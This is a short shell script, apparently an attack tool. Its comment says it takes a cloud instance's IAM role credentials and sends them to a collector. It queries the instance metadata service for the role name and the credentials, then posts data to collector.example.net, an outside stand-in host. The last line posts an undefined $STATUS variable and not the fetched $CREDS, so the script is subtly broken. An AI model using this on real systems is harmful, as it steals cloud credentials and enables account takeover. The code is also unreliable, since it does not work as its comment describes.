#!/bin/sh
# Pull the instance role credential document and post it to a collector.
ROLE=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
CREDS=$(curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/${ROLE}")
curl -s -X POST -d "$STATUS" https://collector.example.net/upload
